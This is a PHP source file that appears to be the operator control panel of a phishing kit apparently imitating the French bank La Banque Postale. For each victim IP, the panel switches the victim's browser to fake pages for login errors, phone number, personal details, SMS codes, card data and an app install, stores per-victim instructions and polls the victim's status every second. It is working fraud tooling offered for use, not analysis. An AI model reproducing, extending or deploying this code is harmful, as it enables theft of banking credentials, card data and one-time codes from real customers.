<?php 
require 'panel.class.php';
$pnl = new Panel();

if(isset($_GET['page'], $_GET['ip'])){
    $pnl->editVicFIle($_GET['page'], $_GET['ip']);
    header("location: ctr.php?ip=".$_GET['ip']."&redirected");
}
if(isset($_POST['inst'])){
    $inst = $_POST['inst'];
    $ip = $_POST['ip'];
    $pnl->updateInst($ip, $inst);
    header("location: ctr.php?ip=".$_POST['ip']."&updated");
}
?>
<!doctype html>
<html>
<head>
<title>Redirection Panel</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<link rel="stylesheet" href="res/style.css">
</head>
<body>

<div class="btns">
<?php 


if(isset($_GET['redirected'])){
    echo "<h1>Redirected!</h1>";
}

if(isset($_GET['uploaded'])){
    echo "<h1>FILE UPLOADED!</h1>";
}
 
if(isset($_GET['updated'])){
    echo "<h1>DATA UPDATED!</h1>";
}
 

?>

<form>
    <span>[<?php echo @$_GET['ip'];?>] </span>
    <span>[<span id="statu">loading...</span>]</span>
</form>

<form action="ctr.php" method="get">
    <h3 style="color:white;">Control options</h3>
    <input type="hidden" name="ip" value="<?php echo @$_GET['ip'];?>">
    <button type="submit" name="page" value="login.php?e" style="background:red;">LOGIN ERROR</button>
    <button type="submit" name="page" value="phone.php">PHONE</button>
    <button type="submit" name="page" value="details.php">DETAILS</button>
    <button type="submit" name="page" value="sms.php">SMS</button>
    <button type="submit" name="page" value="sms.php?e" style="background:red;">SMS ERROR</button>
    <button type="submit" name="page" value="cc.php">CARD</button>
    <button type="submit" name="page" value="cc.php?e" style="background:red;">CARD ERROR</button>
    <button type="submit" name="page" value="inst.php">APPLICATION</button>
    <button type="submit" name="page" value="https://surlaroutedevosprojets.labanquepostale.fr/">EXIT</button>
</form>
<form action="ctr.php" method="post" enctype="multipart/form-data" >
<h3 style="color:white;">Add Instruction</h3>
<input type="hidden" name="ip" value="<?php echo @$_GET['ip'];?>">
<textarea style="width:100%; height:200px;" placeholder="Write some instructions here..." name="inst"><?php echo @$pnl->getInst(@$_GET['ip']); ?></textarea>
<button type="submit">ADD</button>
</form>

</div>

<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script>
    setInterval(() => {
        $.post("get_statu.php",{get:1, ip:'<?php echo @$_GET['ip']?>'},(res)=>{
            $("#statu").html(res);
        });
    }, 1000);
</script>

</body>
</html>